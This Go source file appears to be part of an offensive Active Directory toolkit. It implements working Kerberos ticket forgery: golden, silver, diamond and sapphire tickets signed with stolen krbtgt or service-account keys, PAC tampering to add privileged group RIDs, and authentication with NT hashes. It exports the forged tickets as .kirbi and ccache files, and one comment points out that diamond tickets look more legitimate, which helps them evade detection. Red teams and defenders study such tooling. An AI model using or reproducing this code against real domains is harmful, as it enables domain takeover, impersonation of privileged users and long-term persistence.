package kerberos

import (
	"encoding/hex"
	"fmt"
	"os"
	"strings"

	mtkrb "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
)

// ForgeResult describes a forged ticket and where it was written.
type ForgeResult struct {
	Kind       string // "golden" or "silver"
	Username   string
	SPN        string // silver only
	KirbiPath  string
	CCachePath string
}

// ForgeGolden forges a golden ticket (a TGT for krbtgt/REALM) signed with the
// domain krbtgt key, and writes it as a .kirbi and a ccache. realm is the AD DNS
// domain, domainSID the account-domain SID (S-1-5-21-...), user the impersonated
// account and rid its RID. keyHex is the krbtgt key (32 hex = RC4/NT hash, 64/32
// hex = AES). keyEType overrides the auto-detected encryption type when non-zero.
func ForgeGolden(realm, domainSID, user string, rid uint32, keyHex string, keyEType int, outBase string) (*ForgeResult, error) {
	opts, err := forgeOptions(realm, domainSID, user, rid, keyHex, keyEType)
	if err != nil {
		return nil, err
	}
	ft, err := mtkrb.ForgeGolden(opts)
	if err != nil {
		return nil, fmt.Errorf("forge golden: %w", err)
	}

	res := &ForgeResult{Kind: "golden", Username: user}
	if err := writeKirbi(ft, outBase+"_golden.kirbi", res); err != nil {
		return nil, err
	}

	// ccache: load the forged TGT into a client and export it.
	client := mtkrb.NewClient(user, realm, "")
	defer client.Destroy()
	kirbiBytes, err := ft.KirbiBytes()
	if err == nil {
		if err := client.LoadTGTFromKirbiBytes(kirbiBytes); err == nil {
			if cc, err := client.ExportTGTCCache(); err == nil {
				if data, err := cc.Marshal(); err == nil {
					path := outBase + "_golden.ccache"
					if os.WriteFile(path, data, 0o600) == nil {
						res.CCachePath = path
					}
				}
			}
		}
	}
	return res, nil
}

// ForgeSilver forges a silver ticket (a service ticket for spn) signed with that
// service account's key, and writes it as a .kirbi and a ccache. Parameters match
// ForgeGolden; keyHex is the service account's key.
func ForgeSilver(realm, domainSID, user string, rid uint32, keyHex string, keyEType int, spn, outBase string) (*ForgeResult, error) {
	opts, err := forgeOptions(realm, domainSID, user, rid, keyHex, keyEType)
	if err != nil {
		return nil, err
	}
	ft, err := mtkrb.ForgeSilver(opts, spn)
	if err != nil {
		return nil, fmt.Errorf("forge silver: %w", err)
	}

	res := &ForgeResult{Kind: "silver", Username: user, SPN: spn}
	if err := writeKirbi(ft, outBase+"_silver.kirbi", res); err != nil {
		return nil, err
	}

	client := mtkrb.NewClient(user, realm, "")
	defer client.Destroy()
	if err := client.LoadForgedServiceTicket(ft); err == nil {
		path := outBase + "_silver.ccache"
		if client.ExportServiceTicketCCacheToFile(spn, path) == nil {
			res.CCachePath = path
		}
	}
	return res, nil
}

// ForgeDiamond requests a real TGT with the account's own credentials, then
// re-stamps its PAC with the domain krbtgt key (groupRIDs added, userRID
// overridden when non-zero) and re-signs it: a diamond ticket, which looks far
// more legitimate than a golden one. Needs valid creds, the krbtgt key and KDC
// reachability (kdcHost). Exports a .kirbi and a ccache.
func ForgeDiamond(realm, kdcHost, username, password, hash, keyHex string, userRID uint32, groupRIDs []uint32, outBase string) (*ForgeResult, error) {
	key, err := hex.DecodeString(strings.TrimSpace(keyHex))
	if err != nil {
		return nil, fmt.Errorf("invalid key (expect hex): %w", err)
	}
	kc, err := authedClient(realm, kdcHost, username, password, hash)
	if err != nil {
		return nil, err
	}
	defer kc.Destroy()
	ft, err := kc.ForgeDiamond(key, mtkrb.PACModifications{UserRID: userRID, AddGroupRIDs: groupRIDs})
	if err != nil {
		return nil, fmt.Errorf("forge diamond: %w", err)
	}
	res := &ForgeResult{Kind: "diamond", Username: username}
	if err := writeKirbi(ft, outBase+"_diamond.kirbi", res); err != nil {
		return nil, err
	}
	exportForgedTGT(ft, realm, username, outBase+"_diamond.ccache", res)
	return res, nil
}

// ForgeSapphire obtains a real TGT, harvests a privileged account's genuine PAC
// via S4U2Self+U2U, then grafts it into a TGT signed with the krbtgt key: a
// sapphire ticket. Needs valid creds, the krbtgt key and KDC reachability.
func ForgeSapphire(realm, kdcHost, username, password, hash, keyHex, impersonate string, keyEType int, outBase string) (*ForgeResult, error) {
	key, err := hex.DecodeString(strings.TrimSpace(keyHex))
	if err != nil {
		return nil, fmt.Errorf("invalid key (expect hex): %w", err)
	}
	if keyEType == 0 {
		switch len(key) {
		case 16:
			keyEType = 23
		case 32:
			keyEType = 18
		default:
			return nil, fmt.Errorf("key length %d not a recognised Kerberos key (want 16 or 32 bytes)", len(key))
		}
	}
	kc, err := authedClient(realm, kdcHost, username, password, hash)
	if err != nil {
		return nil, err
	}
	defer kc.Destroy()
	ft, err := kc.ForgeSapphire(mtkrb.SapphireOptions{ImpersonateUser: impersonate, Key: key, KeyEType: keyEType})
	if err != nil {
		return nil, fmt.Errorf("forge sapphire: %w", err)
	}
	res := &ForgeResult{Kind: "sapphire", Username: impersonate}
	if err := writeKirbi(ft, outBase+"_sapphire.kirbi", res); err != nil {
		return nil, err
	}
	exportForgedTGT(ft, realm, username, outBase+"_sapphire.ccache", res)
	return res, nil
}

// authedClient builds a Kerberos client from a password or NT hash and obtains
// a real TGT (diamond/sapphire re-stamp a genuine ticket, so they need one).
func authedClient(realm, kdcHost, username, password, hash string) (*mtkrb.KerberosClient, error) {
	kc := mtkrb.NewClient(username, strings.ToUpper(realm), kdcHost)
	if hash != "" {
		nt := hash
		if i := strings.LastIndex(nt, ":"); i != -1 {
			nt = nt[i+1:] // drop optional LM: prefix
		}
		if err := kc.WithNTHash(nt); err != nil {
			kc.Destroy()
			return nil, fmt.Errorf("invalid NT hash: %w", err)
		}
	} else {
		kc.WithPassword(password)
	}
	if err := kc.GetTGT(); err != nil {
		kc.Destroy()
		return nil, fmt.Errorf("get TGT: %w", err)
	}
	return kc, nil
}

// exportForgedTGT loads a forged TGT into a fresh client and writes it as a
// ccache, recording the path in res (best-effort: a failure leaves CCachePath
// empty and the .kirbi still stands).
func exportForgedTGT(ft *mtkrb.ForgedTicket, realm, username, path string, res *ForgeResult) {
	kirbiBytes, err := ft.KirbiBytes()
	if err != nil {
		return
	}
	c := mtkrb.NewClient(username, strings.ToUpper(realm), "")
	defer c.Destroy()
	if c.LoadTGTFromKirbiBytes(kirbiBytes) != nil {
		return
	}
	cc, err := c.ExportTGTCCache()
	if err != nil {
		return
	}
	data, err := cc.Marshal()
	if err != nil {
		return
	}
	if os.WriteFile(path, data, 0o600) == nil {
		res.CCachePath = path
	}
}

// forgeOptions builds a ForgeOptions from the shared parameters, auto-detecting
// the key encryption type from the key length when keyEType is zero.
func forgeOptions(realm, domainSID, user string, rid uint32, keyHex string, keyEType int) (mtkrb.ForgeOptions, error) {
	key, err := hex.DecodeString(strings.TrimSpace(keyHex))
	if err != nil {
		return mtkrb.ForgeOptions{}, fmt.Errorf("invalid key (expect hex): %w", err)
	}
	if keyEType == 0 {
		switch len(key) {
		case 16:
			keyEType = 23 // RC4-HMAC (NT hash) - the common case; override with --forge-key-etype 17 for AES128
		case 32:
			keyEType = 18 // AES256-CTS-HMAC-SHA1-96
		default:
			return mtkrb.ForgeOptions{}, fmt.Errorf("key length %d not a recognised Kerberos key (want 16 or 32 bytes)", len(key))
		}
	}
	if domainSID == "" {
		return mtkrb.ForgeOptions{}, fmt.Errorf("domain SID required (auto-resolved from the session, or pass it)")
	}
	return mtkrb.ForgeOptions{
		Realm:     realm,
		Username:  user,
		DomainSID: domainSID,
		UserRID:   rid,
		Key:       key,
		KeyEType:  keyEType,
	}, nil
}

// writeKirbi serialises a forged ticket to path and records it in res.
func writeKirbi(ft *mtkrb.ForgedTicket, path string, res *ForgeResult) error {
	data, err := ft.KirbiBytes()
	if err != nil {
		return fmt.Errorf("serialise kirbi: %w", err)
	}
	if err := os.WriteFile(path, data, 0o600); err != nil {
		return fmt.Errorf("write %s: %w", path, err)
	}
	res.KirbiPath = path
	return nil
}
